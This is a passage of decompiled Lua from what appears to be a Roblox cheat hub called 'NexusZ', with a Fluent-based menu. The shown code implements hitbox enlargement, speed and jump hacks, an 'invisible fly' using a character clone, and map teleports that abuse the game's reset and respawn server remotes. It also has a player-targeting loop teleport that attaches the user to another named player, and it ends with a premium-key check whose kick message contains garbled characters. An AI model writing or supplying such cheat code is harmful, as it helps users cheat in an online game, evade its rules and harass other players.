                    u298(v309, Vector3.new(2, 2, 1), 1, BrickColor.new('Medium stone grey'), 'Plastic', true)
                end
            end
        end

        v88.Tab3:AddToggle('MyToggle', {
            Title = 'HitBox Extender',
            Description = '',
            Default = false,
            Callback = function(p311)
                u290 = p311

                if p311 then
                    u304()
                else
                    u310()
                end
            end,
        })
        v88.Tab3:AddSlider('SizeSlider', {
            Title = 'Hitbox Size',
            Min = 2,
            Max = 30,
            Default = 15,
            Rounding = 1,
            Callback = function(p312)
                u288 = Vector3.new(p312, p312, p312)

                if u290 then
                    u304()
                end
            end,
        })

        local _Players4 = game:GetService('Players')
        local _RunService2 = game:GetService('RunService')
        local _LocalPlayer14 = _Players4.LocalPlayer

        if not _LocalPlayer14.Character then
            _LocalPlayer14.CharacterAdded:Wait()
        end

        local _WalkSpeed = v88.Tab4:AddSection('WalkSpeed')
        local u317 = 30
        local u318 = false

        local function v324(p319)
            if u318 then
                if _LocalPlayer14.Character and _LocalPlayer14.Character:FindFirstChild('Humanoid') then
                    local _Humanoid6 = _LocalPlayer14.Character.Humanoid

                    if _LocalPlayer14.Character:FindFirstChild('HumanoidRootPart') then
                        local _MoveDirection = _Humanoid6.MoveDirection
                        local v322 = u317 - _Humanoid6.WalkSpeed
                        local v323 = _MoveDirection * p319 * v322

                        _LocalPlayer14.Character:TranslateBy(v323)
                    end
                else
                    return
                end
            else
                return
            end
        end

        _RunService2.Heartbeat:Connect(v324)
        _WalkSpeed:AddDropdown('SpeedDropdown', {
            Title = 'Speed',
            Values = {
                20,
                30,
                35,
                40,
            },
            Multi = false,
            Default = tostring(u317),
            Callback = function(p325)
                u317 = tonumber(p325)
            end,
        })
        _WalkSpeed:AddButton({
            Title = 'Enable',
            Description = 'Best is 30',
            Callback = function()
                u318 = true
            end,
        })
        _WalkSpeed:AddButton({
            Title = 'Disable',
            Description = '',
            Callback = function()
                u318 = false
            end,
        })
        v88.Tab4:AddSection('Jump Power')

        local _LocalPlayer15 = game:GetService('Players').LocalPlayer
        local u327 = false

        local function u330()
            local _Character5 = _LocalPlayer15.Character

            if _Character5 and _Character5:FindFirstChild('Humanoid') then
                local v329 = u327 and 100 or 50

                _Character5.Humanoid.JumpPower = v329
            end
        end

        v88.Tab4:AddToggle('MyToggle', {
            Title = 'Higher Jump',
            Description = '',
            Default = false,
            Callback = function(p331)
                u327 = p331

                u330()
            end,
        })
        _LocalPlayer15.CharacterAdded:Connect(function()
            wait(0.1)
            u330()
        end)
        v88.Tab4:AddSection('Fly')

        local _RunService3 = game:GetService('RunService')
        local _UserInputService3 = game:GetService('UserInputService')
        local _LocalPlayer16 = game.Players.LocalPlayer
        local _CurrentCamera = workspace.CurrentCamera
        local u336 = {
            invisiblefly = false,
            playerClone = nil,
            flySpeed = 1,
            wasInvisibleFlyEnabled = false,
        }

        local function u338(p337)
            if p337.Character then
                local _ = p337.Character.FindFirstChild
            end
        end
        local function u340(p339)
            if p339.Character then
                local _ = p339.Character.FindFirstChild
            end
        end
        local function u348(p341)
            if u336.invisiblefly and u336.playerClone then
                u336.playerClone:Destroy()

                u336.playerClone = nil
            end

            u336.invisiblefly = p341

            if p341 then
                u336.wasInvisibleFlyEnabled = true

                repeat
                    wait()
                until _LocalPlayer16.Character

                u336.playerClone = _LocalPlayer16.Character:Clone()
                u336.playerClone.Parent = workspace

                while u336.invisiblefly do
                    _RunService3.Heartbeat:Wait()

                    if u336.playerClone and u336.playerClone:FindFirstChild('HumanoidRootPart') then
                        local v342 = u340(_LocalPlayer16)
                        local v343 = u338(_LocalPlayer16)

                        if not (v342 and (v343 and u336.playerClone)) then
                            return
                        end

                        _CurrentCamera.CameraSubject = u336.playerClone:FindFirstChild('Humanoid') or _LocalPlayer16.Character.Humanoid

                        v343:ChangeState('Climbing')
                        _LocalPlayer16.Character:PivotTo(u336.playerClone:GetPivot() + Vector3.new(0, 500, 0))

                        v342.Velocity = Vector3.zero

                        local v344 = _CurrentCamera.CFrame.Position + _CurrentCamera.CFrame.LookVector * 9999

                        u336.playerClone.HumanoidRootPart.CFrame = CFrame.new(u336.playerClone.HumanoidRootPart.Position, Vector3.new(v344.X, u336.playerClone.HumanoidRootPart.Position.Y, v344.Z))
                        u336.playerClone.HumanoidRootPart.Anchored = true
                        u336.playerClone.HumanoidRootPart.CFrame = CFrame.new(u336.playerClone.HumanoidRootPart.Position + v343.MoveDirection / 10 * u336.flySpeed, Vector3.new(v344.X, u336.playerClone.HumanoidRootPart.Position.Y, v344.Z))

                        if _UserInputService3:IsKeyDown(Enum.KeyCode.Space) then
                            u336.playerClone.HumanoidRootPart.CFrame = CFrame.new(u336.playerClone.HumanoidRootPart.Position + Vector3.new(0, 0.2, 0), Vector3.new(v344.X, u336.playerClone.HumanoidRootPart.Position.Y, v344.Z))
                        end
                        if _UserInputService3:IsKeyDown(Enum.KeyCode.LeftShift) then
                            u336.playerClone.HumanoidRootPart.CFrame = CFrame.new(u336.playerClone.HumanoidRootPart.Position - Vector3.new(0, 0.2, 0), Vector3.new(v344.X, u336.playerClone.HumanoidRootPart.Position.Y, v344.Z))
                        end
                    end
                end

                _CurrentCamera.CameraSubject = u338(_LocalPlayer16)

                if u336.playerClone then
                    _LocalPlayer16.Character:PivotTo(u336.playerClone:GetPivot())
                    u336.playerClone:Destroy()

                    u336.playerClone = nil
                end
            elseif u336.wasInvisibleFlyEnabled then
                local v345 = u340(_LocalPlayer16)

                if v345 then
                    local _CFrame = v345.CFrame
                    local v347 = CFrame.new(_CFrame.Position.X, _CFrame.Position.Y - 500, _CFrame.Position.Z)

                    _LocalPlayer16.Character:PivotTo(v347)
                end

                u336.wasInvisibleFlyEnabled = false
            end
        end

        v88.Tab4:AddToggle('InvisibleFlyToggle', {
            Title = 'Invisible Fly (Bug)',
            Default = false,
            Callback = function(p349)
                u348(p349)
            end,
        })
        v88.Tab4:AddSlider('InvFlySlider', {
            Title = 'InvisibleFly Speed',
            Min = 1,
            Max = 15,
            Default = 5,
            Rounding = 1,
            Callback = function(p350)
                u336.flySpeed = p350
            end,
        })

        local u351 = {
            5917762,
            5,
            5,
            13,
            13405801,
            12950139,
            false,
        }
        local u352 = false
        local u353 = nil
        local _LocalPlayer17 = game.Players.LocalPlayer
        local _ReplicatedStorage3 = game:GetService('ReplicatedStorage')
        local u356 = nil

        local function u362()
            local v357 = false
            local _remoteInterface2 = _ReplicatedStorage3:FindFirstChild('remoteInterface')

            if not _remoteInterface2 then
                return false
            end

            local _character2 = _remoteInterface2:FindFirstChild('character')

            if not _character2 then
                return false
            end

            local _reset2 = _character2:FindFirstChild('reset')

            if _reset2 then
                _reset2:InvokeServer()
                task.wait(0.1)
            end

            local _respawn2 = _character2:FindFirstChild('respawn')

            if _respawn2 then
                _respawn2:InvokeServer(unpack(u351))
                task.wait(0.3)

                v357 = true
            end

            return v357
        end
        local function u364()
            if not (u353 and u353.Character) then
                return false
            end

            local _HumanoidRootPart6 = (_LocalPlayer17.Character or _LocalPlayer17.CharacterAdded:Wait()):WaitForChild('HumanoidRootPart', 5)

            if not (_HumanoidRootPart6 and u353.Character) then
                return false
            end

            _HumanoidRootPart6.CFrame = u353.Character.HumanoidRootPart.CFrame

            return true
        end
        local function u366()
            if u356 then
                u356:Disconnect()
            end

            u356 = game:GetService('RunService').Heartbeat:Connect(function()
                if u352 and (u353 and u353.Character) then
                    local _Character6 = _LocalPlayer17.Character

                    if _Character6 and _Character6:FindFirstChild('HumanoidRootPart') then
                        _Character6.HumanoidRootPart.CFrame = u353.Character.HumanoidRootPart.CFrame
                    end
                elseif u356 then
                    u356:Disconnect()

                    u356 = nil
                end
            end)
        end

        v88.Tab5:AddInput('PlayerInput', {
            Title = 'Player Teleporter',
            Default = '',
            Placeholder = 'Enter Player Name',
            Numeric = false,
            Finished = true,
            Callback = function(p367)
                if #p367 >= 3 then
                    local v368, v369, v370 = pairs(game.Players:GetPlayers())
                    local v371 = {}

                    while true do
                        local v372

                        v370, v372 = v368(v369, v370)

                        if v370 == nil then
                            break
                        end
                        if string.find(v372.Name:lower(), p367:lower(), 1, true) or string.find(v372.DisplayName:lower(), p367:lower(), 1, true) then
                            table.insert(v371, v372)
                        end
                    end

                    if #v371 == 1 then
                        u353 = v371[1]

                        if u362() and u364() then
                            if u352 then
                                u366()
                            else
                                u353 = nil
                            end
                        end
                    end
                end
            end,
        })
        v88.Tab5:AddToggle('TeleportToggle', {
            Title = 'Loop Teleport',
            Default = false,
            Callback = function(p373)
                u352 = p373

                if not p373 and u356 then
                    u356:Disconnect()

                    u356 = nil
                    u353 = nil
                end
            end,
        })
        v88.Tab5:AddSection('Teleports')

        local u374 = {
            5917762,
            5,
            5,
            13,
            13405801,
            12950139,
            false,
        }
        local u375 = {
            CFrame.new(1286, 25, -169),
            CFrame.new(1513.0150146484375, 14.353964805603027, -239.69000244140625),
            CFrame.new(1503.6719970703125, 25.200437545776367, 136.9167938232422),
            CFrame.new(1173.9698486328125, 71.32542419433594, -604.4287109375),
            CFrame.new(1632.7591552734375, 94.48167419433594, -694.8118286132813),
            CFrame.new(-271.5625305175781, 25.262937545776367, 443.14508056640625),
            CFrame.new(244.31166076660156, 25.262937545776367, -789.3369140625),
            CFrame.new(-193.63011169433594, 47.49728775024414, 1266.1500244140625),
            CFrame.new(-383.97918701171875, 21.483291625976563, -486.12109375),
            CFrame.new(-1881.626220703125, 14.35396671295166, 383.7140197753906),
            CFrame.new(-2539.364013671875, 115.88792419433594, 561.3760986328125),
            CFrame.new(-1143.6123046875, 14.353963851928711, -1821.26416015625),
            CFrame.new(-1441.9932861328125, 175.2628936767578, -1854.894287109375),
            CFrame.new(802.4169311523438, 14.35396671295166, -1999.3514404296875),
            CFrame.new(1708.0306396484375, 14.35387134552002, 1839.9573974609375),
            CFrame.new(1653.0208740234375, 23.200437545776367, 2289.078125),
            CFrame.new(-1683, 517, 7246),
            CFrame.new(-319, -87, 420),
        }

        local function u381()
            local _ReplicatedStorage4 = game:GetService('ReplicatedStorage')

            if _ReplicatedStorage4 then
                local _remoteInterface3 = _ReplicatedStorage4:FindFirstChild('remoteInterface')

                if _remoteInterface3 then
                    local _character3 = _remoteInterface3:FindFirstChild('character')

                    if _character3 then
                        local _reset3 = _character3:FindFirstChild('reset')

                        if _reset3 then
                            _reset3:InvokeServer()
                        end

                        local _respawn3 = _character3:FindFirstChild('respawn')

                        if _respawn3 then
                            _respawn3:InvokeServer(unpack(u374))
                        end
                    end
                else
                    return
                end
            else
                return
            end
        end
        local function u386(p382)
            u143 = true

            u381()
            task.wait(0.2)

            local _LocalPlayer18 = game.Players.LocalPlayer
            local v384 = _LocalPlayer18.Character or _LocalPlayer18.CharacterAdded:Wait()
            local _HumanoidRootPart7 = v384:WaitForChild('HumanoidRootPart')

            for _ = 1, 3 do
                if v384 then
                    if _HumanoidRootPart7 then
                        _HumanoidRootPart7.CFrame = p382

                        task.wait(0.2)
                    end
                end
            end

            u143 = false
        end

        local _Tab5 = v88.Tab5

        _Tab5:AddButton({
            Title = 'Desert',
            Description = '',
            Callback = function()
                u386(u375[1])
            end,
        })
        _Tab5:AddButton({
            Title = 'Desert Middle',
            Description = '',
            Callback = function()
                u386(u375[2])
            end,
        })
        _Tab5:AddButton({
            Title = 'Desert Temple',
            Description = '',
            Callback = function()
                u386(u375[3])
            end,
        })
        _Tab5:AddButton({
            Title = 'Desert Hill',
            Description = '',
            Callback = function()
                u386(u375[4])
            end,
        })
        _Tab5:AddButton({
            Title = 'Desert Maze',
            Description = '',
            Callback = function()
                u386(u375[5])
            end,
        })
        _Tab5:AddButton({
            Title = 'Main Land',
            Description = '',
            Callback = function()
                u386(u375[6])
            end,
        })
        _Tab5:AddButton({
            Title = 'Near Mainland',
            Description = '',
            Callback = function()
                u386(u375[7])
            end,
        })
        _Tab5:AddButton({
            Title = 'Stone Land',
            Description = '',
            Callback = function()
                u386(u375[8])
            end,
        })
        _Tab5:AddButton({
            Title = 'Middle Iron Mine',
            Description = '',
            Callback = function()
                u386(u375[9])
            end,
        })
        v88.Tab5:AddSection('Jungle')
        _Tab5:AddButton({
            Title = 'Jungle',
            Description = '',
            Callback = function()
                u386(u375[10])
            end,
        })
        _Tab5:AddButton({
            Title = 'Jungle Temple',
            Description = '',
            Callback = function()
                u386(u375[11])
            end,
        })
        _Tab5:AddButton({
            Title = 'Arctic',
            Description = '',
            Callback = function()
                u386(u375[12])
            end,
        })
        _Tab5:AddButton({
            Title = 'Arctic Mountain',
            Description = '',
            Callback = function()
                u386(u375[13])
            end,
        })
        v88.Tab5:AddSection('Boss')
        _Tab5:AddButton({
            Title = 'Kraken',
            Description = '',
            Callback = function()
                u386(u375[14])
            end,
        })
        _Tab5:AddButton({
            Title = 'Volcano',
            Description = '',
            Callback = function()
                u386(u375[15])
            end,
        })
        _Tab5:AddButton({
            Title = 'Titan',
            Description = '',
            Callback = function()
                u386(u375[16])
            end,
        })
        _Tab5:AddButton({
            Title = 'Samurai',
            Description = '',
            Callback = function()
                u386(u375[17])
            end,
        })
        _Tab5:AddButton({
            Title = 'Spider',
            Description = '',
            Callback = function()
                u386(u375[18])
            end,
        })
        v83:SetLibrary(u82)
        v84:SetLibrary(u82)
        v83:IgnoreThemeSettings()
        v83:SetIgnoreIndexes({})
        v84:SetFolder('FluentScriptHub')
        v83:SetFolder('FluentScriptHub/specific-game')
        v84:BuildInterfaceSection(v88.Settings)
        v83:BuildConfigSection(v88.Settings)
        u86:SelectTab(1)

        local v388 = u82

        u82.Notify(v388, {
            Title = 'NexusZ ',
            Content = 'The script has  loaded.',
            Duration = 8,
        })
        v83:LoadAutoloadConfig()

        local _ScreenGui = Instance.new('ScreenGui')

        _ScreenGui.Parent = game.CoreGui

        local _ImageButton = Instance.new('ImageButton')

        _ImageButton.Size = UDim2.new(0, 50, 0, 50)
        _ImageButton.Position = UDim2.new(0, 10, 1, -80)
        _ImageButton.BackgroundColor3 = Color3.fromRGB(85, 170, 255)
        _ImageButton.Image = 'rbxassetid://14252684484'
        _ImageButton.Parent = _ScreenGui

        local _UICorner = Instance.new('UICorner')

        _UICorner.CornerRadius = UDim.new(1, 0)
        _UICorner.Parent = _ImageButton

        _ImageButton.MouseButton1Click:Connect(function()
            u86:Minimize()
        end)

        local _ImageButton2 = Instance.new('ImageButton')

        _ImageButton2.Size = UDim2.new(0, 50, 0, 50)
        _ImageButton2.Position = UDim2.new(0, 10, 1, -80)
        _ImageButton2.BackgroundColor3 = Color3.fromRGB(85, 170, 255)
        _ImageButton2.Image = 'rbxassetid://14252684484'
        _ImageButton2.Visible = false
        _ImageButton2.Parent = _ScreenGui

        _ImageButton2.MouseButton1Click:Connect(function()
            u86:Restore()
        end)
        u86.Minimized:Connect(function(p393)
            _ImageButton.Visible = not p393
            _ImageButton2.Visible = p393
        end)
    else
        _LocalPlayer:Kick('\u{fffd}\u{fffd}\u{fffd}\u{fffd}\u{fffd}\u{fffd} Invalid premium key. Please check your key and try again.')
    end
end
